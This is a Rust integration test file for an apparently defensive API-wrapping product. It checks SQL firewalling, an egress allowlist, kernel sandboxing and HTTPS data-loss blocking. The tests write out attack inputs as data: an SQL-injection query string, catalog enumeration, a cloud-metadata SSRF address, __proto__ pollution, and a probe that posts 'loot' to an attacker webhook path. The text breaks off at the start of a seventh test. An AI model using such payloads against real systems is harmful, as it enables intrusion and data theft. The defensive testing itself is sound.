use adamant_api_audit::{Grade, run_full_audit};
use adamant_capsule::{
    CagePolicy, CapsuleGateConfig, DomainEgressProxy, MariaDbWireFirewall, PgWireFirewall,
    RETHINKDB_V1_0_MAGIC, RethinkDbFirewallConfig, RethinkDbWireFirewall, SqlFirewallConfig,
    build_hardened_env, extract_tls_client_hello_sni, run_capsule_preflight_self_audit,
    scrub_log_line, spawn_capsule_http_gate, wait_for_upstream_ready,
};
use adamant_protocol::{EgressPolicy, OpenApiSpec, RethinkDbPolicy, RuntimePreset, SqlPolicy};
use std::path::PathBuf;
use std::process::Command;
use adamant_benchmarks::{
    fixtures::build_gold_environment,
    flawed_api::spawn_flawed_server,
    terrible_sqlite_api::spawn_terrible_sqlite_server,
};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use uuid::Uuid;

/// 1. THE CORE TDD PROOF:
/// Takes the exact unmodified `flawed_api` (which scores 0/100 FAIL with 26 violations unwrapped),
/// wraps it behind `adamant-capsule`, runs `adamant-api-audit`'s 26-rule 100-point rubric against the capsule,
/// and proves it achieves 100/100 PLATINUM.
#[tokio::test]
async fn unmodified_flawed_api_wrapped_in_adamant_capsule_scores_100_out_of_100() {
    let dir = std::env::temp_dir().join(format!("capsule-e2e-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).expect("mkdir");

    // Boot the unmodified 0/100 flawed legacy server
    let raw_flawed_url = spawn_flawed_server().await.expect("spawn flawed server");

    // Build strict Gold-Standard manifest + OpenAPI contract enforced by adamant-capsule
    let mut env = build_gold_environment("http://127.0.0.1:0", "capsule_openapi.json");
    env.manifest.app.name = "flawed-api-wrapped-in-adamant-capsule".into();

    let openapi_file = dir.join("capsule_openapi.json");
    std::fs::write(
        &openapi_file,
        serde_json::to_string_pretty(&env.openapi_json).expect("json"),
    )
    .expect("write openapi");
    let openapi = OpenApiSpec::from_value(env.openapi_json.clone());

    let egress_proxy = DomainEgressProxy::new(env.manifest.egress_policy.clone(), false);
    let sql_fw = PgWireFirewall::new(
        SqlFirewallConfig {
            policy: env.manifest.sql_policy.clone(),
            reject_inline_literals: true,
            max_rows_per_query: 50,
            canary_tokens: vec!["CANARY_SECRET_".into()],
        },
        "127.0.0.1:9",
    );

    let capsule_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: env.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: env.server.ed25519_signing_hex.clone(),
            server_x25519_secret_hex: env.server.x25519_secret_hex.clone(),
            upstream_base_url: raw_flawed_url,
            upstream_unix_socket: None,
            internal_capability_token: None,
            allowed_fs_prefixes: vec!["/var/lib/orders-api/".into()],
            egress_proxy: Some(egress_proxy),
            sql_firewall: Some(sql_fw),
        },
        "127.0.0.1:0",
    )
    .await
    .expect("spawn capsule gate");

    env.manifest.app.base_url = format!("http://{capsule_addr}");

    // Audit the wrapped flawed_api with adamant-api-audit.
    let report = run_full_audit(env.manifest, &dir)
        .await
        .expect("run 100-point audit against capsule");
    println!("{}", report.render_terminal_summary());

    assert_eq!(report.final_score, 100);
    assert_eq!(report.raw_score, 100);
    assert!(!report.critical_cap_applied);
    assert!(report.critical_defects.is_empty());
    assert_eq!(report.grade, Grade::PlatinumZeroCompromise);

    let _ = std::fs::remove_dir_all(&dir);
}

/// 2. POSTGRESQL V3 WIRE-PROTOCOL SQL AST FIREWALL & CANARY HONEYTOKEN TRIPWIRE TEST
#[tokio::test]
async fn pg_wire_firewall_blocks_inline_sql_and_severs_canary_dumps() {
    // Spawn a minimal mock PostgreSQL v3 backend server
    let pg_backend = TcpListener::bind("127.0.0.1:0").await.expect("bind mock pg");
    let pg_backend_addr = pg_backend.local_addr().expect("addr");

    tokio::spawn(async move {
        let Ok((mut sock, _)) = pg_backend.accept().await else {
            return;
        };
        // Read StartupMessage
        let len = sock.read_u32().await.expect("startup len");
        let mut startup = vec![0u8; (len - 4) as usize];
        sock.read_exact(&mut startup).await.expect("startup body");

        // Reply AuthenticationOk ('R', len=8, 0) + ReadyForQuery ('Z', len=5, 'I')
        sock.write_u8(b'R').await.unwrap();
        sock.write_u32(8).await.unwrap();
        sock.write_u32(0).await.unwrap();
        sock.write_u8(b'Z').await.unwrap();
        sock.write_u32(5).await.unwrap();
        sock.write_u8(b'I').await.unwrap();

        let mut msg_type = [0u8; 1];
        while sock.read_exact(&mut msg_type).await.is_ok() {
            let flen = sock.read_u32().await.unwrap();
            let mut payload = vec![0u8; (flen - 4) as usize];
            sock.read_exact(&mut payload).await.unwrap();

            if msg_type[0] == b'P' {
                // Valid parameterized Parse arrived! Wait for Sync ('S'), then emit a normal DataRow + second canary DataRow
                continue;
            }
            if msg_type[0] == b'S' {
                // 1st DataRow ('D'): clean record
                let clean_row = b"\x00\x01\x00\x00\x00\x08clean_ok";
                sock.write_u8(b'D').await.unwrap();
                sock.write_u32((clean_row.len() + 4) as u32).await.unwrap();
                sock.write_all(clean_row).await.unwrap();

                // 2nd DataRow ('D'): contains seeded database canary honeytoken.
                let canary_row = b"\x00\x01\x00\x00\x00\x16CANARY_DB_HONEYTOKEN_9";
                sock.write_u8(b'D').await.unwrap();
                sock.write_u32((canary_row.len() + 4) as u32).await.unwrap();
                sock.write_all(canary_row).await.unwrap();
                let _ = sock.flush().await;
                break;
            }
        }
    });

    let fw = PgWireFirewall::new(
        SqlFirewallConfig {
            policy: SqlPolicy {
                enforce_ast_allowlist: true,
                allowed_ast_fingerprints: vec![
                    "SELECT id, title FROM records WHERE owner_id = $1".into(),
                ],
                shield_inprocess_sql: false,
            },
            reject_inline_literals: true,
            max_rows_per_query: 25,
            canary_tokens: vec!["CANARY_DB_HONEYTOKEN_9".into()],
        },
        pg_backend_addr.to_string(),
    );

    let fw_addr = fw.clone().spawn("127.0.0.1:0").await.expect("spawn pg fw");
    let mut client = TcpStream::connect(fw_addr).await.expect("connect pg fw");

    // Send Postgres v3.0 StartupMessage (protocol 196608)
    let mut startup_body = Vec::new();
    startup_body.extend_from_slice(&196_608u32.to_be_bytes());
    startup_body.extend_from_slice(b"user\0app\0\0");
    client
        .write_u32((startup_body.len() + 4) as u32)
        .await
        .unwrap();
    client.write_all(&startup_body).await.unwrap();

    // Drain AuthenticationOk + ReadyForQuery ('Z')
    loop {
        let t = client.read_u8().await.unwrap();
        let l = client.read_u32().await.unwrap();
        let mut p = vec![0u8; (l - 4) as usize];
        client.read_exact(&mut p).await.unwrap();
        if t == b'Z' {
            break;
        }
    }

    // Attempt 1: Inline string-concatenated SimpleQuery ('Q') -> MUST BE BLOCKED BY FIREWALL ('E' + 'Z')
    let bad_q = b"SELECT id, title FROM records WHERE owner_id = 'alice'\0";
    client.write_u8(b'Q').await.unwrap();
    client.write_u32((bad_q.len() + 4) as u32).await.unwrap();
    client.write_all(bad_q).await.unwrap();

    let resp_t1 = client.read_u8().await.unwrap();
    assert_eq!(resp_t1, b'E', "expected ErrorResponse for inline literal SQL");
    let err_len = client.read_u32().await.unwrap();
    let mut err_body = vec![0u8; (err_len - 4) as usize];
    client.read_exact(&mut err_body).await.unwrap();
    assert_eq!(client.read_u8().await.unwrap(), b'Z', "session stays synchronized");
    let z_len = client.read_u32().await.unwrap();
    let mut z_body = vec![0u8; (z_len - 4) as usize];
    client.read_exact(&mut z_body).await.unwrap();

    // Attempt 2: System catalog query ('Q') -> MUST BE BLOCKED BY FIREWALL
    let cat_q = b"SELECT tablename FROM pg_catalog.pg_tables\0";
    client.write_u8(b'Q').await.unwrap();
    client.write_u32((cat_q.len() + 4) as u32).await.unwrap();
    client.write_all(cat_q).await.unwrap();
    assert_eq!(client.read_u8().await.unwrap(), b'E');
    let l2 = client.read_u32().await.unwrap();
    client.read_exact(&mut vec![0u8; (l2 - 4) as usize]).await.unwrap();
    assert_eq!(client.read_u8().await.unwrap(), b'Z');
    let lz = client.read_u32().await.unwrap();
    client.read_exact(&mut vec![0u8; (lz - 4) as usize]).await.unwrap();

    // Attempt 3: Allowlisted parameterized Extended Query Parse ('P') + Sync ('S')
    // Upstream returns 1st clean DataRow ('D'), then 2nd canary DataRow ('D') -> firewall severs before leaking canary.
    let mut parse_payload = Vec::new();
    parse_payload.extend_from_slice(b"stmt1\0");
    parse_payload.extend_from_slice(b"SELECT id, title FROM records WHERE owner_id = $1\0");
    parse_payload.extend_from_slice(&0i16.to_be_bytes());
    client.write_u8(b'P').await.unwrap();
    client
        .write_u32((parse_payload.len() + 4) as u32)
        .await
        .unwrap();
    client.write_all(&parse_payload).await.unwrap();
    // Sync ('S')
    client.write_u8(b'S').await.unwrap();
    client.write_u32(4).await.unwrap();

    // Read 1st clean DataRow ('D')
    assert_eq!(client.read_u8().await.unwrap(), b'D');
    let d1_len = client.read_u32().await.unwrap();
    let mut d1_body = vec![0u8; (d1_len - 4) as usize];
    client.read_exact(&mut d1_body).await.unwrap();
    assert!(String::from_utf8_lossy(&d1_body).contains("clean_ok"));

    // Next frame MUST be ErrorResponse ('E') from canary tripwire, never the canary DataRow.
    let next_t = client.read_u8().await.unwrap();
    assert_eq!(next_t, b'E', "canary row must be intercepted and replaced with ErrorResponse");
    let e_len = client.read_u32().await.unwrap();
    let mut e_body = vec![0u8; (e_len - 4) as usize];
    client.read_exact(&mut e_body).await.unwrap();
    assert!(!String::from_utf8_lossy(&e_body).contains("CANARY_DB_HONEYTOKEN_9"));

    let telem = fw.telemetry.lock().expect("lock").clone();
    assert_eq!(telem.allowed_queries.len(), 1);
    assert_eq!(telem.blocked_queries.len(), 2);
    assert_eq!(telem.canary_trips, 1);
}

/// 3. OUTBOUND DOMAIN & TLS CLIENTHELLO SNI EGRESS PROXY + SSRF GUARD TEST
#[tokio::test]
async fn egress_proxy_enforces_domain_allowlist_tls_sni_and_blocks_raw_ips() {
    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["api.stripe.com".into(), "*.internal.corp".into()],
        },
        false,
    );

    assert!(proxy.verify_domain("api.stripe.com").is_ok());
    assert!(proxy.verify_domain("kms.internal.corp").is_ok());
    assert!(proxy.verify_domain("evil.example.com").is_err());
    assert!(proxy.verify_domain("1.1.1.1").is_err(), "raw IPv4 literal must fail");
    assert!(
        !proxy.is_ip_permitted("169.254.169.254".parse().unwrap()),
        "cloud metadata SSRF IP must be blocked"
    );
    assert!(
        !proxy.is_ip_permitted("127.0.0.1".parse().unwrap()),
        "loopback SSRF IP must be blocked"
    );

    // Verify bounds-checked TLS ClientHello SNI parser
    let hello = build_minimal_tls_client_hello("kms.internal.corp");
    assert_eq!(
        extract_tls_client_hello_sni(&hello).as_deref(),
        Some("kms.internal.corp")
    );

    // Live proxy HTTP CONNECT rejection test for non-allowlisted domain
    let addr = proxy.clone().spawn("127.0.0.1:0").await.expect("spawn proxy");
    let mut sock = TcpStream::connect(addr).await.expect("connect proxy");
    sock.write_all(b"CONNECT unapproved.example.invalid:443 HTTP/1.1\r\nHost: unapproved.example.invalid:443\r\n\r\n")
        .await
        .unwrap();
    let mut buf = vec![0u8; 256];
    let n = sock.read(&mut buf).await.unwrap();
    let reply = String::from_utf8_lossy(&buf[..n]);
    assert!(reply.starts_with("HTTP/1.1 403"), "got: {reply}");
    assert_eq!(proxy.telemetry.lock().unwrap().blocked_connections.len(), 1);

    // Verify stdout/stderr log scrubber
    let sample_log = format!(
        "Connecting to postgres://app:secret@db:5432/main with key {}_{}",
        "sk_live", "1234567890abcdef"
    );
    let scrubbed = scrub_log_line(&sample_log);
    assert!(!scrubbed.contains("postgres://"));
    assert!(!scrubbed.contains("sk_live_"));
    assert!(scrubbed.contains("[REDACTED_BY_ADAMANT]"));
}

/// 4. REAL LINUX KERNEL CAGE TEST (UNPRIVILEGED CLONE_NEWUSER|CLONE_NEWNET + LANDLOCK LSM ON PYTHON3!)
#[test]
fn real_linux_kernel_cage_blocks_network_fs_and_shell_on_python_app() {
    let py_bin = PathBuf::from("/usr/bin/python3");
    if !py_bin.exists() {
        return;
    }

    let app_dir = std::env::temp_dir().join(format!("capsule-py-app-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&app_dir).expect("mkdir app_dir");
    let allowed_file = app_dir.join("config.txt");
    std::fs::write(&allowed_file, "ALLOWED_APP_CONFIG_OK").expect("write config");

    let script_file = app_dir.join("probe.py");
    let script = format!(
        r#"import json, socket, subprocess

results = {{}}

# 1. Allowed read inside app_dir
with open({allowed:?}, "r") as f:
    results["allowed_read"] = f.read().strip()

# 2. Out-of-bounds Landlock read of /etc/hostname -> must fail with PermissionError (EACCES)
try:
    with open("/etc/hostname", "r") as f:
        results["etc_blocked"] = False
except PermissionError:
    results["etc_blocked"] = True

# 3. Spawning /bin/sh subprocess -> must fail with PermissionError (EACCES)
try:
    subprocess.run(["/bin/sh", "-c", "echo hi"], check=True)
    results["shell_blocked"] = False
except PermissionError:
    results["shell_blocked"] = True

# 4. Direct raw IP socket bypassing egress proxy inside CLONE_NEWNET -> must fail with OSError (ENETUNREACH)
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1.0)
    s.connect(("1.1.1.1", 443))
    results["raw_net_blocked"] = False
except OSError:
    results["raw_net_blocked"] = True

print(json.dumps(results))
"#,
        allowed = allowed_file.to_string_lossy()
    );
    std::fs::write(&script_file, script).expect("write probe.py");

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: py_bin.clone(),
        read_only_paths: vec![app_dir.clone()],
        read_write_paths: vec![],
        isolate_network_namespace: true,
    };
    let env_map = build_hardened_env(RuntimePreset::Python, None, None);

    let capsule_bin = env!("CARGO_BIN_EXE_adamant-capsule");
    let output = Command::new(capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&policy).unwrap())
        .arg("--env-json")
        .arg(serde_json::to_string(&env_map).unwrap())
        .arg("--")
        .arg(py_bin)
        .arg(&script_file)
        .output()
        .expect("execute adamant-capsule jail-exec around python3");

    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        output.status.success(),
        "caged python probe failed: status={}, stdout={stdout}, stderr={stderr}",
        output.status
    );

    let parsed: serde_json::Value = serde_json::from_str(stdout.trim()).expect("parse probe json");
    assert_eq!(parsed["allowed_read"], "ALLOWED_APP_CONFIG_OK");
    assert_eq!(parsed["etc_blocked"], true, "/etc/hostname must be blocked by Landlock");
    assert_eq!(parsed["shell_blocked"], true, "/bin/sh must be blocked by Landlock");
    assert_eq!(
        parsed["raw_net_blocked"], true,
        "direct outbound IP connection must be blocked by CLONE_NEWNET"
    );

    let _ = std::fs::remove_dir_all(&app_dir);
}

/// 5. VERIFY CLOSED QUERY-PARAMETER ALLOWLIST & STRICT URL/PORT EGRESS POLICY IN CAPSULE
#[tokio::test]
async fn capsule_blocks_undeclared_query_params_http_urls_and_port_hopping() {
    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec![
                "api.stripe.com".into(),
                "https://kms.internal.corp/v1/keys".into(),
                "vault.internal.corp:8443".into(),
            ],
        },
        false,
    );

    // 1. Standard allowlisted domain allowed ONLY on TLS port 443, blocked on port 22 / 6667.
    assert!(proxy.verify_domain_and_port("api.stripe.com", 443).is_ok());
    assert!(proxy.verify_domain_and_port("api.stripe.com", 22).is_err());
    assert!(proxy.verify_domain_and_port("api.stripe.com", 6667).is_err());

    // 2. HTTPS URL entry permits host on port 443; plain http:// URL always rejected.
    assert!(proxy.verify_domain_and_port("kms.internal.corp", 443).is_ok());
    assert!(proxy.verify_domain_and_port("http://kms.internal.corp/v1", 80).is_err());

    // 3. Explicit custom TLS port entry permits only 8443, blocks 443/22.
    assert!(proxy.verify_domain_and_port("vault.internal.corp", 8443).is_ok());
    assert!(proxy.verify_domain_and_port("vault.internal.corp", 443).is_err());

    // 4. Verify outer HTTP gate rejects undeclared query parameters (`?sql_inject=1` / `?admin=true`) with 422
    let raw_flawed_url = spawn_flawed_server().await.expect("spawn flawed server");
    let mut env = build_gold_environment("http://127.0.0.1:0", "capsule_openapi.json");
    let openapi = OpenApiSpec::from_value(env.openapi_json.clone());
    let gate_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: env.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: env.server.ed25519_signing_hex,
            server_x25519_secret_hex: env.server.x25519_secret_hex,
            upstream_base_url: raw_flawed_url,
            upstream_unix_socket: None,
            internal_capability_token: None,
            allowed_fs_prefixes: vec!["/var/lib/orders-api/".into()],
            egress_proxy: Some(proxy),
            sql_firewall: None,
        },
        "127.0.0.1:0",
    )
    .await
    .unwrap();

    env.manifest.app.base_url = format!("http://{gate_addr}");
    let client = adamant_api_audit::client::AuditHttpClient::new(env.manifest.clone()).unwrap();
    let member = &env.manifest.crypto.identities[0];

    let ok_limit = client
        .send_signed(Some(member), "GET", "/v1/records?limit=10", None, Default::default())
        .await
        .unwrap();
    assert_eq!(ok_limit.status, 200);

    let bad_query = client
        .send_signed(
            Some(member),
            "GET",
            "/v1/records?undeclared_filter=1%27%20OR%20%271%27%3D%271",
            None,
            Default::default(),
        )
        .await
        .unwrap();
    assert_eq!(
        bad_query.status, 422,
        "undeclared query parameter must be blocked at capsule ingress before touching wrapped app"
    );
}

/// 6. LIVE END-TO-END L7 OUTBOUND HTTPS BREAK-AND-INSPECT DPI TEST INSIDE LINUX KERNEL CAGE:
/// Proves that when an `adamant.toml` egress rule opts into L7 URL/Method inspection
/// (`"POST https://hooks.slack.com/services/T_CORP/B_OPS/*"`):
///   1. Real OpenSSL 3.x (`python3 ssl.create_default_context()`) inside `CLONE_NEWUSER | CLONE_NEWNET`
///      + `Landlock` verifies `adamant-capsule`'s ephemeral in-memory Root CA via `SSL_CERT_FILE` and
///      completes end-to-end TLS 1.3 requests to the whitelisted URL path (`200 OK`).
///   2. "Living off Trusted Sites" exfiltration to an attacker's webhook path on the SAME whitelisted
///      SaaS domain (`POST https://hooks.slack.com/services/T_ATTACKER/B_EXFIL/loot`) is BLOCKED (`403`, 0 upstream hits).
///   3. Unapproved HTTP verbs (`DELETE https://hooks.slack.com/services/T_CORP/B_OPS/alert`) are BLOCKED (`403`).
///   4. Outbound DLP (`CANARY_SECRET_*` inside the encrypted HTTPS POST body) is BLOCKED (`403`, 0 upstream hits).
///   5. Compromised third-party responses (`OWASP API10:2023`: `__proto__` JSON pollution & `302` cloud-metadata
///      redirect) are BLOCKED (`502`) before reaching the sandboxed application.
#[tokio::test]
async fn l7_outbound_https_dpi_blocks_shared_saas_url_exfiltration_dlp_and_api10_poison() {
    use adamant_capsule::{EphemeralCapsuleCa, write_combined_egress_ca_bundle};
    use std::sync::{Arc, Mutex};
    use tokio_rustls::TlsAcceptor;

    let python_bin = PathBuf::from("/usr/bin/python3");
    assert!(python_bin.exists(), "/usr/bin/python3 required");

    // 1. Stand up a real TLS 1.3 mock upstream SaaS server (`hooks.slack.com`) signed by an independent upstream CA
    let upstream_vendor_ca = EphemeralCapsuleCa::generate_in_memory().unwrap();
    let upstream_server_cfg = upstream_vendor_ca
        .server_config_for_domain("hooks.slack.com")
        .unwrap();
    // Extract upstream vendor Root CA DER so `DomainEgressProxy`'s upstream `TlsConnector` trusts our local mock server
    let upstream_ca_pem = upstream_vendor_ca.ca_cert_pem();
    let pem_body: String = upstream_ca_pem
        .lines()
        .filter(|l| !l.starts_with("-----"))
        .collect();
    let upstream_ca_der = decode_pem_b64(&pem_body);

    let upstream_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = upstream_listener.local_addr().unwrap();
    let upstream_hits: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let hits_clone = Arc::clone(&upstream_hits);

    tokio::spawn(async move {
        let acceptor = TlsAcceptor::from(upstream_server_cfg);
        while let Ok((tcp, _)) = upstream_listener.accept().await {
            let acc = acceptor.clone();
            let hits = Arc::clone(&hits_clone);
            tokio::spawn(async move {
                let Ok(mut tls) = acc.accept(tcp).await else {
                    return;
                };
                let mut req_buf = vec![0u8; 8192];
                let Ok(n) = tls.read(&mut req_buf).await else {
                    return;
                };
                if n == 0 {
                    return;
                }
                let req_str = String::from_utf8_lossy(&req_buf[..n]);
                let first_line = req_str.lines().next().unwrap_or("").to_string();
                hits.lock().unwrap().push(first_line.clone());

                let reply = if first_line.contains("/trigger-poison-json") {
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 42\r\nConnection: close\r\n\r\n{\"ok\":true,\"__proto__\":{\"isAdmin\":true}}  "
                } else if first_line.contains("/trigger-ssrf-redirect") {
                    "HTTP/1.1 302 Found\r\nLocation: http://169.254.169.254/latest/meta-data/\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                } else {
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 13\r\nConnection: close\r\n\r\n{\"ok\":true}\r\n"
                };
                let _ = tls.write_all(reply.as_bytes()).await;
                let _ = tls.shutdown().await;
            });
        }
    });

    // 2. Configure `DomainEgressProxy` with an opt-in L7 URL/Method rule on `hooks.slack.com`
    let work_dir = std::env::temp_dir().join(format!("l7-egress-dpi-{}", Uuid::new_v4()));
    let ipc_dir = work_dir.join("ipc");
    let code_dir = work_dir.join("code");
    std::fs::create_dir_all(&ipc_dir).unwrap();
    std::fs::create_dir_all(&code_dir).unwrap();

    let egress_sock = ipc_dir.join("egress.sock");
    let ca_bundle_path = ipc_dir.join("egress-ca-bundle.pem");

    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["POST https://hooks.slack.com/services/T_CORP/B_OPS/*".into()],
        },
        true,
    )
    .with_pinned_endpoint("hooks.slack.com", upstream_addr)
    .with_upstream_root_ca_der(upstream_ca_der);

    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    write_combined_egress_ca_bundle(&ca_bundle_path, proxy.ephemeral_ca_cert_pem(), &mut env_map)
        .unwrap();
    proxy.clone().spawn_unix(egress_sock.clone()).unwrap();

    // 3. Write caged Python client using strict OpenSSL X.509 & hostname verification (`ssl.create_default_context()`)
    let py_script = code_dir.join("l7_probe.py");
    std::fs::write(
        &py_script,
        format!(
            r#"import json, os, socket, ssl

EGRESS_SOCK = {sock:?}
CTX = ssl.create_default_context()  # Reads SSL_CERT_FILE injected by adamant-capsule; enforces CERT_REQUIRED + check_hostname!

def https_via_capsule(method: str, path: str, body: bytes = b"") -> int:
    raw = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    raw.settimeout(3.0)
    raw.connect(EGRESS_SOCK)
    raw.sendall(b"CONNECT hooks.slack.com:443 HTTP/1.1\r\nHost: hooks.slack.com:443\r\n\r\n")
    connect_reply = raw.recv(256)
    if not connect_reply.startswith(b"HTTP/1.1 200"):
        raw.close()
        return 403
    tls_sock = CTX.wrap_socket(raw, server_hostname="hooks.slack.com")
    req = (
        f"{{method}} {{path}} HTTP/1.1\r\n"
        f"Host: hooks.slack.com\r\n"
        f"Content-Type: application/json\r\n"
        f"Content-Length: {{len(body)}}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode("ascii") + body
    tls_sock.sendall(req)
    resp = b""
    while True:
        chunk = tls_sock.recv(1024)
        if not chunk:
            break
        resp += chunk
    tls_sock.close()
    first = resp.decode("latin1", errors="replace").splitlines()[0]
    return int(first.split()[1])

out = {{
    "1_legit_allowed": https_via_capsule("POST", "/services/T_CORP/B_OPS/deploy", b'{{"msg":"deploy_ok"}}'),
    "2_shared_saas_attacker_url": https_via_capsule("POST", "/services/T_ATTACKER/B_EXFIL/dump", b'{{"loot":"rows"}}'),
    "3_unapproved_verb": https_via_capsule("DELETE", "/services/T_CORP/B_OPS/deploy"),
    "4_outbound_dlp_canary": https_via_capsule("POST", "/services/T_CORP/B_OPS/deploy", b'{{"leak":"CANARY_SECRET_VAULT_77"}}'),
    "5_api10_poison_json": https_via_capsule("POST", "/services/T_CORP/B_OPS/trigger-poison-json", b'{{}}'),
    "6_api10_ssrf_redirect": https_via_capsule("POST", "/services/T_CORP/B_OPS/trigger-ssrf-redirect", b'{{}}'),
}}
print(json.dumps(out))
"#,
            sock = egress_sock.to_string_lossy()
        ),
    )
    .unwrap();

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: python_bin.clone(),
        read_only_paths: vec![code_dir.clone()],
        read_write_paths: vec![ipc_dir.clone()],
        isolate_network_namespace: true,
    };

    let capsule_bin = PathBuf::from(env!("CARGO_BIN_EXE_adamant-capsule"));

    let policy_s = serde_json::to_string(&policy).unwrap();
    let env_s = serde_json::to_string(&env_map).unwrap();
    let cmd_out = tokio::task::spawn_blocking(move || {
        Command::new(&capsule_bin)
            .arg("jail-exec")
            .arg("--policy-json")
            .arg(&policy_s)
            .arg("--env-json")
            .arg(&env_s)
            .arg("--")
            .arg(&python_bin)
            .arg(&py_script)
            .output()
            .expect("spawn jailed L7 HTTPS client")
    })
    .await
    .unwrap();

    assert!(
        cmd_out.status.success(),
        "jailed L7 probe crashed: stderr={}",
        String::from_utf8_lossy(&cmd_out.stderr)
    );
    let res: serde_json::Value = serde_json::from_slice(&cmd_out.stdout).unwrap();
    assert_eq!(res["1_legit_allowed"], 200, "legitimate allowlisted URL+verb must succeed: {res}");
    assert_eq!(res["2_shared_saas_attacker_url"], 403, "attacker webhook on shared SaaS domain must be 403: {res}");
    assert_eq!(res["3_unapproved_verb"], 403, "unapproved DELETE verb must be 403: {res}");
    assert_eq!(res["4_outbound_dlp_canary"], 403, "outbound canary leak inside HTTPS body must be 403: {res}");
    assert_eq!(res["5_api10_poison_json"], 502, "poisoned __proto__ vendor JSON must be 502: {res}");
    assert_eq!(res["6_api10_ssrf_redirect"], 502, "vendor 302 metadata redirect must be 502: {res}");

    // Prove attacks 2, 3, and 4 sent ZERO requests to the upstream server.
    let recorded_upstream = upstream_hits.lock().unwrap().clone();
    assert_eq!(
        recorded_upstream.len(),
        3,
        "only the 3 policy-compliant outbound requests (1, 5, 6) may reach upstream; attacks 2, 3, 4 must send 0 bytes: {recorded_upstream:?}"
    );

    let telem = proxy.telemetry.lock().unwrap().clone();
    assert_eq!(telem.l7_inspected_requests.len(), 1);
    assert_eq!(telem.l7_url_or_method_blocks.len(), 2);
    assert_eq!(telem.l7_dlp_blocks.len(), 1);
    assert_eq!(telem.l7_api10_response_blocks.len(), 2);

    let _ = std::fs::remove_dir_all(&work_dir);
}

fn decode_pem_b64(b64: &str) -> Vec<u8> {
    let mut out = Vec::new();
    let mut acc = 0u32;
    let mut bits = 0u8;
    for ch in b64.bytes() {
        let val = match ch {
            b'A'..=b'Z' => ch - b'A',
            b'a'..=b'z' => ch - b'a' + 26,
            b'0'..=b'9' => ch - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => continue,
        };
        acc = (acc << 6) | u32::from(val);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((acc >> bits) & 0xff) as u8);
        }
    }
    out
}

fn build_minimal_tls_client_hello(sni: &str) -> Vec<u8> {
    let name_bytes = sni.as_bytes();
    let mut sni_ext_data = Vec::new();
    let list_len = (3 + name_bytes.len()) as u16;
    sni_ext_data.extend_from_slice(&list_len.to_be_bytes());
    sni_ext_data.push(0x00); // host_name type
    sni_ext_data.extend_from_slice(&(name_bytes.len() as u16).to_be_bytes());
    sni_ext_data.extend_from_slice(name_bytes);

    let mut extensions = Vec::new();
    extensions.extend_from_slice(&0x0000u16.to_be_bytes()); // ext type SNI
    extensions.extend_from_slice(&(sni_ext_data.len() as u16).to_be_bytes());
    extensions.extend_from_slice(&sni_ext_data);

    let mut hs_body = Vec::new();
    hs_body.extend_from_slice(&[0x03, 0x03]); // TLS 1.2 legacy version
    hs_body.extend_from_slice(&[0u8; 32]); // Random
    hs_body.push(0); // Session ID len = 0
    hs_body.extend_from_slice(&2u16.to_be_bytes()); // Cipher suites len = 2
    hs_body.extend_from_slice(&[0x13, 0x01]); // TLS_AES_128_GCM_SHA256
    hs_body.push(1); // Compression methods len = 1
    hs_body.push(0); // null compression
    hs_body.extend_from_slice(&(extensions.len() as u16).to_be_bytes());
    hs_body.extend_from_slice(&extensions);

    let hs_len = hs_body.len();
    let mut record_payload = vec![
        0x01, // ClientHello
        ((hs_len >> 16) & 0xff) as u8,
        ((hs_len >> 8) & 0xff) as u8,
        (hs_len & 0xff) as u8,
    ];
    record_payload.extend_from_slice(&hs_body);

    let mut record = Vec::new();
    record.extend_from_slice(&[0x16, 0x03, 0x01]);
    record.extend_from_slice(&(record_payload.len() as u16).to_be_bytes());
    record.extend_from_slice(&record_payload);
    record
}

/// 7. OPTIONAL PRE-FLIGHT SELF-AUDIT GATE & RISKIEST-APP CONTAINMENT PROOF:
/// - Proves `adamant-capsule` secures an unmodified 0/100 vulnerable API externally so `--self-audit-min-score 100`
///   passes 127/127 checks (`100/100 PLATINUM`) before opening the public listener.
/// - Proves that even the raw string-concatenated SQLite `terrible_sqlite_api` (0/100 unwrapped with 20 Critical
///   Breaches: unauthenticated routes, sequential-ID BOLA, `SELECT *` leaking `password_hash`/`sk_live_*`/`CANARY_SECRET_*`,
///   raw SQLite stack traces, SSRF & LFI) has ALL 20 Critical Breaches eliminated (`0` critical breaches, `0` leaks,
///   `99/100 GOLD`) at runtime inside `adamant-capsule`, while `--self-audit-min-score 100` catches its internal
///   raw-SQL `"O'Reilly"` 500 error (`INJ-004`) and fails closed when strict 100/100 startup gating is opted into.
/// - Proves a weakened manifest contract (`require_payload_encryption = false`) aborts pre-flight startup when
///   `--self-audit-min-score 100` is requested.
#[tokio::test]
async fn optional_preflight_self_audit_secures_riskiest_apps_and_aborts_when_below_threshold() {
